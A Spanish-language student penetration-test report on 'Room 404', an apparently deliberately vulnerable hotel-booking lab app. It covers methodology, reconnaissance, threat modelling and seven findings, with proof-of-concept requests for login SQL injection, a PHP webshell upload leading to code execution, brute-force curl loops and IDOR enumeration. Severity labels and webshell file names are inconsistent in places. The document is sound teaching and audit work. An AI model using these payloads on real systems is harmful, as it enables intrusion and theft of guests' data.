# Informe Técnico — Auditoría de Seguridad de Room 404

**Curso:** ITI-922, Seguridad de TI II · Universidad Técnica Nacional
**Pareja auditora:** Roiner · _(Compañero)_
**Aplicación objetivo:** Room 404 — `https://room404.iti922.tusandbox.com` (reservas de hotel)
**Modalidad:** Caja negra · **Estándares:** PTES · OWASP WSTG v4.2 · OWASP Top 10:2025
**Fecha:** _(pendiente)_

> Extensión objetivo: **15–25 páginas sin anexos.** Responsables entre paréntesis en cada sección.

---

## 1. Portada

<div align="center">

**Universidad Técnica Nacional**
Ingeniería del Software · ITI-922, Seguridad de TI II

---

# Informe Técnico de Auditoría de Seguridad
## Pentesting de Caja Negra — Aplicación "Room 404"

**Aplicación auditada:** `https://room404.iti922.tusandbox.com` (reservas de hotel)

**Pareja auditora:** Roiner Durán · _(Compañero)_
**Profesor:** Misael Matamoros Soto
**Fecha:** diciembre 2026

**Clasificación: CONFIDENCIAL** — Contiene detalles de vulnerabilidades explotables.

</div>

## 2. Resumen ejecutivo técnico

Se realizó una auditoría de seguridad de caja negra sobre la aplicación de reservas de hotel
**Room 404**, siguiendo PTES y la OWASP WSTG v4.2, clasificando los hallazgos con el OWASP Top
10:2025. En una ventana corta de pruebas se identificaron, explotaron y documentaron **7
vulnerabilidades confirmadas** distribuidas en **6 categorías** del OWASP Top 10.

### Hallazgos por severidad

| Severidad | Cantidad | IDs |
|---|---|---|
| 🔴 Crítico | 2 | V-01, V-06 |
| 🟠 Alto | 3 | V-02, V-04, V-07 |
| 🟡 Medio | 2 | V-03, V-05 |
| 🟢 Bajo | 0 | — |

### Hallazgos más críticos

- **V-01 — Inyección SQL en el login (CVSS 9.8):** permite iniciar sesión como **Administrador**
  sin credenciales válidas, de forma remota y no autenticada.
- **V-06 — Subida de archivos sin restricción → RCE (CVSS 9.8):** cualquier usuario registrado
  puede subir un webshell `.php` como "comprobante de pago" y ejecutar comandos en el servidor,
  obteniendo control del contenedor de la aplicación.

Ambos hallazgos se encadenan con **V-07 (contraseñas en MD5)** y **V-02 (IDOR en reservas)** para
lograr el compromiso total de la aplicación y la exposición de los datos de todos los huéspedes.

### Conclusión sobre la postura de seguridad

La postura de seguridad de Room 404 es **crítica**. Existen múltiples vías independientes para que un
atacante externo tome control del sistema y acceda a la totalidad de los datos con esfuerzo bajo y
sin conocimiento previo. La aplicación **no es apta para operar con datos reales** sin corregir, de
forma prioritaria, al menos los dos hallazgos críticos.

## 3. Alcance y reglas de engagement

### 3.1 Objetivos de la auditoría
Evaluar, desde la perspectiva de un atacante externo (caja negra), la seguridad de la aplicación de
reservas de hotel Room 404: identificar, explotar y documentar vulnerabilidades, demostrar su
impacto con PoC reproducibles y entregar recomendaciones de remediación priorizadas.

### 3.2 Alcance — en alcance
- **Única aplicación:** `https://room404.iti922.tusandbox.com`, a través de su URL pública.
- **Funcionalidades evaluadas:** registro, inicio de sesión, búsqueda de hoteles, detalle de hotel y
  reseñas, flujo de reserva (incluida la subida de comprobante), "Mis reservas", detalle y
  cancelación de reservas, y panel de administración.

### 3.3 Fuera de alcance
- Las otras 7 aplicaciones de la caja negra.
- La infraestructura de la caja: proxy inverso, Docker, sistema operativo y máquina virtual.
- Cualquier sistema externo a la caja negra.

### 3.4 Cuentas usadas
- Cuenta creada por la pareja mediante el registro público (`testuno@example.com`), de bajo privilegio.
- Acceso de administrador **obtenido durante las pruebas** mediante la explotación de V-01 (no provisto).
- No se usaron credenciales reales ni datos personales reales.

### 3.5 Técnicas permitidas y prohibidas
- **Permitidas:** pruebas web manuales y automatizadas contra la aplicación asignada, explotación de
  vulnerabilidades y post-explotación **dentro del contenedor** de Room 404.
- **Prohibidas (respetadas):** ataques de denegación de servicio, salir del contenedor hacia el
  anfitrión, atacar el proxy/SO/otras apps, y consultar material del Proyecto 1 o a sus autores.

### 3.6 Ventana de pruebas, limitaciones y suposiciones
- **Ventana:** sesión de pruebas de diciembre de 2026 (ver fechas en la bitácora).
- **Limitaciones:** entorno de laboratorio reiniciable (`vagrant destroy -f && vagrant up`); los
  datos sembrados pueden variar tras un reinicio.
- **Suposiciones:** la aplicación es intencionalmente vulnerable con fines educativos; los datos de
  huéspedes son ficticios.

## 4. Metodología _(2–3 pág. · Roiner)_

La auditoría se condujo siguiendo el **Penetration Testing Execution Standard (PTES)** como
marco del proceso y la **OWASP Web Security Testing Guide (WSTG) v4.2** como catálogo de
pruebas. Los hallazgos se clasificaron contra el **OWASP Top 10:2025**, se mapearon a su **CWE**
y se calificaron con **CVSS v3.1** (vector completo documentado por hallazgo).

Todas las pruebas se realizaron en modalidad **caja negra**: desde la perspectiva de un atacante
externo, únicamente a través de la URL pública `https://room404.iti922.tusandbox.com`, sin acceso
al código fuente, al servidor ni a materiales de los autores de la aplicación. El análisis fue
**manual con apoyo de herramientas**; las salidas automáticas se verificaron a mano para descartar
falsos positivos.

### 4.1 Aplicación de las 7 fases de PTES

| Fase PTES | Cómo se aplicó en esta auditoría | Producto |
|---|---|---|
| **1. Pre-engagement** | Se definió el alcance (solo Room 404), las reglas de engagement y la ventana de pruebas a partir del contrato simulado. | Doc. de alcance (§3) |
| **2. Intelligence Gathering** | Mapeo de páginas y endpoints con proxy, fuzzing de rutas, fingerprinting tecnológico, revisión de archivos expuestos y análisis del login/sesión. (WSTG-INFO, WSTG-CONF) | Mapa + tabla de entradas (§5) |
| **3. Threat Modeling** | Identificación de activos del negocio hotelero, vectores de ataque y amenazas priorizadas según OWASP Top 10:2025. | Matriz y diagrama (§6) |
| **4. Vulnerability Analysis** | Cada funcionalidad se probó contra las categorías WSTG (ATHN, AUTHZ, SESS, INPV, ERRH, CRYP, BUSL, CLNT) registrando hallazgos candidatos con ubicación y evidencia. | Lista de candidatos |
| **5. Exploitation** | Cada hallazgo se confirmó con una PoC controlada y reproducible, documentando payload, petición/respuesta HTTP y capturas. | PoC por hallazgo (§7) |
| **6. Post-Exploitation** | Evaluación de escalamiento de privilegios, datos accesibles, persistencia y cadenas de ataque, sin salir del contenedor de la aplicación. | Análisis de impacto (§8) |
| **7. Reporting** | Calificación CVSS, priorización de la remediación y redacción del informe técnico y ejecutivo. | Ambos informes |

### 4.2 Técnicas WSTG v4.2 aplicadas

- **WSTG-INFO / WSTG-CONF** — Recolección de información y pruebas de configuración.
- **WSTG-ATHN** — Autenticación (fuerza bruta, políticas de contraseña, mensajes de error).
- **WSTG-AUTHZ** — Autorización (IDOR, escalamiento vertical/horizontal, forced browsing).
- **WSTG-SESS** — Gestión de sesiones (tokens, cookies, JWT, expiración).
- **WSTG-INPV** — Validación de entradas (SQLi, XSS, inyecciones).
- **WSTG-ERRH** — Manejo de errores (fugas de información en mensajes).
- **WSTG-CRYP** — Criptografía (TLS, almacenamiento, secretos débiles).
- **WSTG-BUSL** — Lógica de negocio (manipulación de precios, flujos de reserva).
- **WSTG-CLNT** — Lado cliente (XSS reflejado/almacenado, controles del navegador).

### 4.3 Tabla de herramientas

> Completar la columna **Versión** con la que realmente usaron (ej. `nmap --version`).

| Herramienta | Versión | Propósito | Fase PTES |
|---|---|---|---|
| Burp Suite Community / OWASP ZAP | _(completar)_ | Proxy interceptor, repetición de peticiones, mapeo | 2–5 |
| Nmap | _(completar)_ | Descubrimiento de servicios y fingerprinting | 2 |
| WhatWeb | _(completar)_ | Identificación de tecnologías web | 2 |
| ffuf / Gobuster | _(completar)_ | Fuzzing de directorios y archivos | 2 |
| Nikto | _(completar)_ | Escaneo de configuraciones inseguras | 2–4 |
| SQLMap | _(completar)_ | Confirmación y explotación de SQLi | 4–5 |
| Hydra | _(completar)_ | Fuerza bruta de autenticación | 4 |
| jwt_tool | _(completar)_ | Análisis y manipulación de JWT | 4 |
| cURL | _(completar)_ | Peticiones manuales y scripts de PoC | 2–5 |
| CyberChef | _(completar)_ | Decodificación / análisis de datos | 4–5 |
| DevTools del navegador | _(completar)_ | Inspección de tráfico y lado cliente | 2–5 |

### 4.4 Ambiente de pruebas

- **Objetivo:** `https://room404.iti922.tusandbox.com` (contenedor dentro de la caja negra, IP 192.168.56.80).
- **Sistema atacante:** Kali Linux en la red host-only `192.168.56.0/24`.
- **Intercepción:** Burp Suite / ZAP con su certificado CA instalado en el navegador de pruebas.
- **Restablecimiento de estado:** `vagrant destroy -f && vagrant up` cuando una prueba alteró los datos.

## 5. Reconocimiento _(3–5 pág. · Roiner)_

### 5.1 Mapa de la aplicación
Mediante navegación con proxy y extracción de enlaces/formularios se identificó la estructura de la
aplicación. Páginas públicas: `index.php` (home con buscador), `acerca.php`, `hotel.php?id=N`
(detalle de hotel con reseñas), `login.php`, `registro.php`. Páginas autenticadas:
`mis_reservas.php`, `ver_reserva.php?id=N`, `reservar.php?habitacion=N`, `cancelar_reserva.php?id=N`.
Zona de administración: `admin/index.php`, `admin/hoteles.php`, `admin/habitaciones.php`,
`admin/reservas.php`. Evidencia: `recon_map_01.png`.

### 5.2 Fingerprinting tecnológico
A partir de las cabeceras HTTP (`recon_headers_01.png`):
- **Servidor web:** nginx (sin versión expuesta).
- **Lenguaje:** PHP **8.4.27** (expuesto en `X-Powered-By` → ver V-03).
- **Gestión de sesión:** cookie `PHPSESSID` (no JWT).
- **TLS:** certificado válido de Let's Encrypt.
- Mediante RCE (V-06) se confirmó: contenedor Debian (kernel 6.1), web root `/var/www/html`, base de
  datos MariaDB (host `db`).

### 5.3 Tabla de puntos de entrada

| ID | Tipo | Ubicación (URL) | Método | Parámetros | Auth requerida |
|---|---|---|---|---|---|
| E01 | Home / buscador | `/index.php` | GET/POST | _(por confirmar)_ | No |
| E02 | Info estática | `/acerca.php` | GET | — | No |
| E03 | Detalle de hotel | `/hotel.php?id=N` | GET | `id` (numérico) | No |
| E04 | Autenticación | `/login.php` | POST | `email`, `password` | No |
| E05 | Reservas del usuario | `/mis_reservas.php` | GET | _(id de reserva?)_ | Sí |
| E06 | Panel de administración | `/admin/index.php` | GET | _(por confirmar)_ | Sí (admin) |

> Tecnología: nginx + PHP 8.4.27, sesiones vía cookie `PHPSESSID`.

### 5.4 Mecanismos de autenticación y sesión
- **Registro público** (`registro.php`): campos `nombre`, `email`, `password`. Sin política de
  contraseñas — acepta valores triviales como `123` (ver V-04).
- **Login** (`login.php`, POST con `email`/`password`): vulnerable a inyección SQL con bypass de
  autenticación (ver V-01). No aplica bloqueo tras intentos fallidos (ver V-04).
- **Sesión:** cookie `PHPSESSID` con vida de 30 días (`Max-Age=2592000`), **sin** atributos
  `HttpOnly` ni `Secure` (ver V-03). Existen dos roles: `cliente` y `admin`.

### 5.5 Archivos y recursos expuestos
- `X-Powered-By` revela la versión de PHP; faltan cabeceras de seguridad (ver V-03).
- Mensajes de error PHP verbosos que revelan rutas absolutas (`/var/www/html/...`), por
  `display_errors = On` (ver V-03 y V-06).
- Directorio `/uploads/` accesible (HTTP 403 al listado, pero sirve y **ejecuta** los archivos
  subidos → base de V-06).
- Panel `admin/` protegido correctamente contra acceso no autenticado (prueba negativa documentada).

## 6. Modelado de amenazas _(2–3 pág. · Compañero, con aporte técnico de Roiner)_
### 6.1 Activos críticos

| Activo | Descripción | Propiedad CIA prioritaria |
|---|---|---|
| Datos personales de huéspedes | Nombre, correo, reservas, fechas | Confidencialidad |
| Credenciales de usuarios | Contraseñas y cuentas (incl. admin) | Confidencialidad / Integridad |
| Servidor de la aplicación | Contenedor que ejecuta Room 404 | Integridad / Disponibilidad |
| Integridad de las reservas | Estado de pago y disponibilidad | Integridad |
| Panel de administración | Gestión de hoteles, habitaciones y reservas | Integridad / Confidencialidad |

### 6.2 Vectores de ataque
- Entradas de usuario sin sanitizar (login, campos de formulario) → inyección.
- Identificadores manipulables en la URL (`ver_reserva.php?id=`) → control de acceso.
- Carga de archivos (comprobante de pago) → ejecución de código.
- Autenticación sin protección contra fuerza bruta → compromiso de cuentas.
- Configuración y almacenamiento de secretos deficientes → exposición de información.

### 6.3 Amenazas priorizadas (OWASP Top 10:2025)

| Amenaza | Vector | Categoría | Prioridad |
|---|---|---|---|
| Toma de control del servidor | Upload → RCE | A04 | Crítica |
| Acceso admin sin credenciales | SQLi en login | A03 | Crítica |
| Robo masivo de datos de huéspedes | IDOR + volcado de BD | A01 / A02 | Alta |
| Compromiso de cuentas | Fuerza bruta + MD5 | A07 / A02 | Alta |
| Fraude en reservas | Lógica de negocio | A04 | Media |

### 6.4 Diagrama de superficie de ataque

```
                 Internet / Atacante externo
                          |  HTTPS (443)
                          v
        +------------------------------------------+
        |        Room 404 (nginx + PHP 8.4)        |
        |                                          |
        |  PUBLICO (sin login)                     |
        |   - registro.php   <- pass debil (A07)   |
        |   - login.php      <- SQLi bypass (A03)  |
        |   - index.php?q=   (buscador, seguro)    |
        |   - hotel.php?id=  (resenas)             |
        |                                          |
        |  AUTENTICADO (cliente)                   |
        |   - ver_reserva.php?id= <- IDOR (A01)    |
        |   - reservar.php (comprobante) <- RCE    |
        |   - /uploads/*.php  <- ejecuta codigo    |
        |                                          |
        |  ADMIN                                   |
        |   - admin/* (protegido)                  |
        |                                          |
        |  DATOS: MariaDB (passwords MD5 - A02)    |
        +------------------------------------------+
```

## 7. Análisis detallado de vulnerabilidades _(8–12 pág.)_

> Reparto: Roiner y Compañero redactan la **mitad de las fichas** cada uno.
> Repetir esta plantilla por cada hallazgo (mínimo 5, de 5 categorías distintas).

### Hallazgo V-01: Inyección SQL en el login con bypass de autenticación y toma de cuenta de administrador — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A03 – Injection**
  - WSTG: **WSTG-INPV-05 (SQL Injection)** y **WSTG-ATHN-04 (bypass de autenticación)**
  - CWE: **CWE-89 (SQL Injection)** / **CWE-287 (Improper Authentication)**
  - CVSS v3.1: **9.8 (Crítico)** — Vector: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **b. Ubicación:** Funcionalidad de inicio de sesión · `POST /login.php` · parámetro **`email`**.
- **c. Descripción técnica e impacto:** El parámetro `email` se concatena sin sanitizar en la
  consulta SQL de autenticación. Un payload que cierra la cadena y añade una condición siempre
  verdadera (`' OR '1'='1' -- -`) hace que la consulta devuelva el primer usuario de la tabla
  (la cuenta **Administrador**), autenticando al atacante **sin credenciales válidas**. Impacto:
  acceso administrativo total de forma remota y no autenticada.
- **d. PoC paso a paso:**
  1. Petición de ataque:
     ```http
     POST /login.php HTTP/2
     Host: room404.iti922.tusandbox.com
     Content-Type: application/x-www-form-urlencoded

     email=' OR '1'='1' -- -&password=x
     ```
  2. Respuesta: `HTTP/2 302` con `Location: index.php` y una cookie `PHPSESSID` autenticada
     (vs. la línea base con credenciales inválidas, que devuelve `HTTP/2 200` y re-muestra el login).
     Evidencia: `login_baseline_01.png`, `login_sqli_01.png`.
  3. Confirmación de la sesión con la cookie obtenida:
     `GET /index.php` → la página responde **"Hola, Administrador"**, muestra el enlace al panel
     **`admin/index.php`** y la opción **logout**. Evidencia: `login_sqli_admin_01.png`.
- **e. Acceso obtenido:** Sesión autenticada con rol **Administrador** y acceso al panel de
  administración (`/admin/index.php`). Reproducible siempre; el payload no depende de datos previos.
- **f. Remediación:**
  - *Inmediata (workaround):* aplicar consultas parametrizadas / sentencias preparadas en el login
    y rechazar la entrada con comillas o comentarios SQL.
  - *Permanente:* usar PDO/MySQLi con **prepared statements** en toda la app, validar y normalizar
    entradas, almacenar contraseñas con `password_hash()` y verificarlas en el código (no en SQL),
    y aplicar el principio de mínimo privilegio a la cuenta de base de datos.

### Hallazgo V-02: Referencia directa a objetos insegura (IDOR) en `ver_reserva.php` — exposición de reservas de otros huéspedes — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A01 – Broken Access Control**
  - WSTG: **WSTG-ATHZ-04 (IDOR)**
  - CWE: **CWE-639 (Authorization Bypass Through User-Controlled Key)**
  - CVSS v3.1: **6.5 (Medio)** — Vector: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
    _(subir a 7.5 si además se pueden modificar/cancelar reservas ajenas)_
- **b. Ubicación:** Detalle de reserva · `GET /ver_reserva.php?id=N` · parámetro **`id`**.
- **c. Descripción técnica e impacto:** El endpoint devuelve el detalle de una reserva según el
  `id` de la URL **sin verificar que la reserva pertenezca al usuario autenticado**. Un usuario de
  bajo privilegio puede enumerar `id=1,2,3…` y leer datos personales de otros huéspedes
  (nombre, correo, hotel, habitación y fechas). Impacto: fuga de datos personales (PII) de clientes.
- **d. PoC paso a paso:**
  1. Crear una cuenta normal en `/registro.php` e iniciar sesión (usuario sin reservas propias).
  2. Solicitar reservas ajenas por enumeración:
     ```http
     GET /ver_reserva.php?id=1 HTTP/2
     Host: room404.iti922.tusandbox.com
     Cookie: PHPSESSID=<sesión del usuario normal>
     ```
  3. Respuesta `HTTP/2 200` con el detalle de la **Reserva #1** (Hotel Arenal View) y la
     **Reserva #2** (Hotel Pura Vida), incluyendo cliente, correo y fechas — ninguna del usuario.
     Evidencia: `idor_ver_reserva_01.png`, `idor_ver_reserva_02.png`.
- **e. Datos obtenidos:** Datos personales de huéspedes (nombre, correo electrónico), hotel,
  habitación, fechas de estadía y estado de pago de reservas que no pertenecen al atacante.
  Ejemplo real extraído con el usuario "Test Uno" (sin reservas propias):
  `Reserva #1 — Cliente: Ana Cliente · Email: ana@mail.cr · Hotel Arenal View · Sencilla ·
  2026-12-01 a 2026-12-03 · estado: pagada`. Reproducible por simple enumeración del parámetro `id`.
- **f. Remediación:**
  - *Inmediata (workaround):* validar en `ver_reserva.php` que `reserva.usuario_id` coincida con
    el id del usuario en sesión antes de mostrar el detalle; devolver 403 en caso contrario.
  - *Permanente:* aplicar control de acceso a nivel de objeto (ownership check) en todos los
    endpoints que reciben identificadores, usar identificadores no predecibles (UUID) y centralizar
    la verificación de autorización.
### Hallazgo V-03: Configuración de seguridad deficiente — fuga de versión, cabeceras de seguridad ausentes y cookie de sesión sin `HttpOnly`/`Secure` — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A05 – Security Misconfiguration**
  - WSTG: **WSTG-INFO-02 / WSTG-CONF-07 / WSTG-SESS-02**
  - CWE: **CWE-16 (Configuration)** / **CWE-200 (Information Exposure)** / **CWE-1004 (Cookie sin HttpOnly)**
  - CVSS v3.1: **5.3 (Medio)** — Vector: `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N`
- **b. Ubicación:** Respuestas HTTP de toda la aplicación · cabeceras de `/` y cookie `PHPSESSID`.
- **c. Descripción técnica e impacto:**
  1. La cabecera `X-Powered-By: PHP/8.4.27` revela la versión exacta del intérprete, facilitando
     la búsqueda de exploits específicos.
  2. Faltan cabeceras de seguridad: **sin** `Strict-Transport-Security` (HSTS), `Content-Security-Policy`,
     `X-Frame-Options` ni `X-Content-Type-Options` → expone a clickjacking, MIME sniffing y degradación a HTTP.
  3. La cookie de sesión `PHPSESSID` se emite **sin el atributo `HttpOnly`** (accesible desde
     JavaScript → robo de sesión si hay XSS) y **sin `Secure`**, con una vida de 30 días (`Max-Age=2592000`).
- **d. PoC paso a paso:**
  ```http
  GET / HTTP/2
  Host: room404.iti922.tusandbox.com
  ```
  Respuesta (extracto):
  ```
  x-powered-by: PHP/8.4.27
  set-cookie: PHPSESSID=...; expires=...; Max-Age=2592000; path=/; SameSite=Lax
  (sin Strict-Transport-Security, Content-Security-Policy, X-Frame-Options, X-Content-Type-Options;
   la cookie no incluye HttpOnly ni Secure)
  ```
  Evidencia: `recon_headers_01.png`, `misconfig_headers_01.png`.
- **e. Datos/condiciones:** Observable en cualquier respuesta de la app, sin autenticación.
- **f. Remediación:**
  - *Inmediata:* ocultar `X-Powered-By` (`expose_php = Off`), marcar la cookie con `HttpOnly`,
    `Secure` y reducir su vida útil (`session.cookie_httponly=1`, `session.cookie_secure=1`).
  - *Permanente:* añadir cabeceras de seguridad en el servidor web (HSTS, CSP, X-Frame-Options,
    X-Content-Type-Options) y revisar la configuración con una línea base (CIS/OWASP ASVS).
### Hallazgo V-04: Fallos de autenticación — ausencia de protección contra fuerza bruta y política de contraseñas débil — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A07 – Identification and Authentication Failures**
  - WSTG: **WSTG-ATHN-03 (lockout) / WSTG-ATHN-07 (política de contraseñas)**
  - CWE: **CWE-307 (Improper Restriction of Excessive Authentication Attempts)** / **CWE-521 (Weak Password Requirements)**
  - CVSS v3.1: **7.5 (Alto)** — Vector: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **b. Ubicación:** `POST /login.php` (sin bloqueo) y `POST /registro.php` (sin política de contraseñas).
- **c. Descripción técnica e impacto:**
  1. El login **no implementa bloqueo de cuenta, CAPTCHA ni limitación de intentos**: 10 intentos
     fallidos consecutivos contra una cuenta válida (`ana@mail.cr`) devolvieron todos `HTTP 200` sin
     ninguna penalización. Permite ataques de fuerza bruta / credential stuffing automatizados (Hydra).
  2. El registro **acepta contraseñas triviales** como `123`, sin requisitos de longitud/complejidad.
- **d. PoC paso a paso:**
  1. Fuerza bruta sin bloqueo:
     ```bash
     for i in $(seq 1 10); do curl -s -o /dev/null -w "%{http_code}\n" -X POST \
       https://room404.iti922.tusandbox.com/login.php \
       --data-urlencode "email=ana@mail.cr" --data-urlencode "password=incorrecta$i"; done
     # => 10x HTTP 200, sin bloqueo
     ```
  2. Contraseña débil aceptada:
     ```bash
     curl -s -o /dev/null -w "%{http_code}\n" -X POST \
       https://room404.iti922.tusandbox.com/registro.php \
       --data-urlencode "nombre=Debil" --data-urlencode "email=debil@example.com" \
       --data-urlencode "password=123"   # => HTTP 302 (cuenta creada)
     ```
  Evidencia: `auth_bruteforce_01.png`, `auth_weakpass_01.png`.
- **e. Datos/condiciones:** Explotable sin autenticación previa. Habilita el compromiso masivo de cuentas.
- **f. Remediación:**
  - *Inmediata:* limitar intentos por IP/cuenta con bloqueo temporal o backoff; exigir contraseñas
    de al menos 8–12 caracteres con complejidad.
  - *Permanente:* implementar rate limiting, CAPTCHA tras N fallos, MFA, detección de credential
    stuffing y verificación contra listas de contraseñas comprometidas.
### Hallazgo V-05: Fallo de lógica de negocio — reserva marcada como "pagada" sin pago verificado — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A04 – Insecure Design**
  - WSTG: **WSTG-BUSL-01 / WSTG-BUSL-02**
  - CWE: **CWE-840 (Business Logic Errors)** / **CWE-602 (Client-Side Enforcement of Server-Side Security)**
  - CVSS v3.1: **6.5 (Medio)** — Vector: `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **b. Ubicación:** `POST /reservar.php` · opción **"Confirmar sin pagar"** · campo `comprobante`.
- **c. Descripción técnica e impacto:** El flujo de reserva permite confirmar una reserva con la
  opción "Confirmar sin pagar" adjuntando un archivo arbitrario como "comprobante". La reserva
  resultante queda en estado **"pagada"** sin ninguna validación real del pago. Impacto: fraude —
  un cliente obtiene reservas confirmadas/pagadas sin desembolsar dinero; pérdida directa de ingresos.
- **d. PoC paso a paso:** Enviar la reserva de la habitación 1 con fechas válidas y un archivo
  cualquiera en `comprobante`; la reserva #3 creada aparece en *Mis reservas* con estado **"pagada"**.
  Evidencia: `a04_reserva_pagada_01.png`.
- **e. Datos/condiciones:** Explotable por cualquier usuario autenticado de bajo privilegio.
- **f. Remediación:** validar el pago contra una pasarela real antes de marcar "pagada"; no confiar
  en la acción del cliente; registrar el estado de pago solo tras confirmación del proveedor de pagos.

### Hallazgo V-06: Subida de archivos sin restricción → Ejecución Remota de Código (RCE) — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A04 – Insecure Design** (también relacionado con A05)
  - WSTG: **WSTG-BUSL-09 (Upload of Malicious Files)**
  - CWE: **CWE-434 (Unrestricted Upload of File with Dangerous Type)**
  - CVSS v3.1: **9.8 (Crítico)** — Vector: `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`
- **b. Ubicación:** `POST /reservar.php` · campo `comprobante` (file) → archivo servido en `/uploads/`.
- **c. Descripción técnica e impacto:** El campo "comprobante de pago" acepta **cualquier tipo de
  archivo**, conserva el **nombre y la extensión originales** y lo almacena en `/uploads/`, un
  directorio donde el servidor **ejecuta PHP**. Un atacante sube un archivo `.php` (webshell) y lo
  invoca por URL, logrando **ejecución remota de código** en el contenedor de la aplicación.
- **d. PoC paso a paso:**
  1. Crear `poc_room404.php` con `<?php echo "RCE_POC_ROOM404_OK"; ?>`.
  2. Enviarlo como `comprobante` en una reserva (`POST /reservar.php`, `multipart/form-data`).
  3. El detalle de la reserva muestra `Comprobante: poc_room404.php`; la ruta real es `/uploads/poc_room404.php`.
  4. `GET /uploads/poc_room404.php` → la respuesta imprime **`RCE_POC_ROOM404_OK`**, confirmando
     que el servidor ejecutó el código. Evidencia: `rce_upload_01.png`, `rce_exec_01.png`.
- **e. Acceso obtenido:** Ejecución de código PHP arbitrario en el servidor (webshell), base para
  ejecutar comandos del sistema y acceder a datos y configuración de la aplicación (ver §8).
- **f. Remediación:**
  - *Inmediata:* rechazar extensiones ejecutables, validar el tipo MIME real, renombrar los archivos
    con un nombre aleatorio y extensión fija, y desactivar la ejecución de PHP en `/uploads/`
    (`php_admin_flag engine off` / configuración de nginx).
  - *Permanente:* almacenar los archivos fuera del *document root* o en un servicio de objetos,
    servirlos vía un manejador que nunca los interprete, y escanear el contenido subido.

### Hallazgo V-07: Almacenamiento de contraseñas con hash débil (MD5 sin sal) — _(Roiner)_

- **a. Clasificación:**
  - OWASP Top 10:2025: **A02 – Cryptographic Failures**
  - WSTG: **WSTG-ATHN-07 / WSTG-CRYP-04**
  - CWE: **CWE-916 (Use of Password Hash With Insufficient Computational Effort)** / **CWE-759 (sin sal)**
  - CVSS v3.1: **7.5 (Alto)** — Vector: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **b. Ubicación:** Tabla `usuarios`, columna `password` (hash de autenticación).
- **c. Descripción técnica e impacto:** Las contraseñas se almacenan como **MD5 sin sal**, un
  algoritmo criptográficamente roto y rápido de forzar. Las contraseñas sembradas son además
  triviales (`admin`, `1234`). Cualquier compromiso de la base de datos (p. ej. vía la RCE de V-06)
  expone todas las credenciales, que se recuperan en segundos con diccionarios o tablas rainbow.
- **d. PoC paso a paso:** Tras obtener RCE (V-06), lectura de `db/room404.sql`:
  ```sql
  INSERT INTO usuarios (nombre, email, password, rol) VALUES
   ('Administrador','admin@room404.cr', MD5('admin'),  'admin'),
   ('Ana Cliente',  'ana@mail.cr',      MD5('1234'),   'cliente'),
   ('Luis Cliente', 'luis@mail.cr',     MD5('1234'),   'cliente');
  ```
  Los hashes MD5 corresponden a contraseñas triviales, verificables al instante.
  Evidencia: `a02_md5_dump_01.png`.
- **e. Datos obtenidos:** Credenciales de los 3 usuarios, incluida la cuenta **admin**.
  Cadena de explotación documentada: subida de archivo (V-06) → RCE → lectura de la BD.
- **f. Remediación:**
  - *Inmediata:* re-hashear las contraseñas con `password_hash()` (bcrypt/argon2) en el próximo login
    y forzar el cambio de contraseñas triviales.
  - *Permanente:* usar `password_hash()`/`password_verify()` con bcrypt o Argon2id, aplicar política
    de contraseñas y rotar las credenciales comprometidas.

## 8. Post-explotación _(3–5 pág. · lidera Compañero)_

### 8.1 Cadena de ataque principal: usuario anónimo → RCE → compromiso total

```
[1] Registro público (usuario de bajo privilegio)
      │  POST /registro.php (acepta pass débil "123")
      ▼
[2] Subida de webshell como "comprobante de pago"   (V-06, CWE-434)
      │  POST /reservar.php  comprobante=poc.php  → /uploads/poc.php
      ▼
[3] Ejecución Remota de Código                       (V-06)
      │  GET /uploads/s.php?c=<comando>   → uid=33(www-data)
      ▼
[4] Lectura de la base de datos y el código fuente
      │  cat config/db.php  (room404/room404)  ·  cat db/room404.sql
      ▼
[5] Volcado de credenciales (MD5 trivial)            (V-07, CWE-916)
      │  admin@room404.cr = MD5('admin')
      ▼
[6] Toma de cuenta de Administrador  → control total de la aplicación
```

> Ruta alternativa de acceso admin sin registro: **SQLi en el login (V-01)** con
> `' OR '1'='1' -- -` → sesión de Administrador directa.

### 8.2 Análisis por hallazgo crítico

| Aspecto | V-01 (SQLi login) | V-06 (Upload → RCE) |
|---|---|---|
| **Acceso inicial** | No autenticado | Usuario normal (registro público) |
| **Escalamiento** | Directo a admin | www-data → lectura de credenciales admin |
| **Persistencia** | Reutilizar el bypass o la cookie admin | Webshell en `/uploads/` (hasta reconstruir la caja) |
| **Datos accesibles** | Todo el panel admin | Código fuente, BD completa, credenciales |
| **Confidencialidad** | Alta (PII, reservas) | Alta (toda la BD) |
| **Integridad** | Alta (admin puede modificar) | Alta (RCE escribe en el server) |
| **Disponibilidad** | Media | Alta (control del contenedor) |

### 8.3 Datos accesibles
- **Credenciales:** 3 usuarios (incl. admin) con contraseñas MD5 triviales.
- **PII de huéspedes:** nombres, correos, hoteles, fechas y estado de pago de todas las reservas.
- **Configuración:** credenciales de BD (`room404`/`room404`), web root `/var/www/html`, contenedor `d99f96a578f1`.

> **Alcance respetado:** toda la post-explotación se realizó **dentro del contenedor de Room 404**;
> no se intentó salir al anfitrión ni tocar otras aplicaciones (conforme a las reglas de engagement).

## 9. Matriz de vulnerabilidades _(1–2 pág. · Roiner)_

| ID | Nombre | Categoría OWASP | CWE | CVSS | Severidad | Estado |
|---|---|---|---|---|---|---|
| V-01 | SQLi en login → bypass de autenticación (admin) | A03 Injection | CWE-89 | 9.8 | Crítico | Confirmado |
| V-06 | Subida de archivos sin restricción → RCE | A04 Insecure Design | CWE-434 | 9.8 | Crítico | Confirmado |
| V-02 | IDOR en `ver_reserva.php` (PII de huéspedes) | A01 Broken Access Control | CWE-639 | 6.5 | Alto | Confirmado |
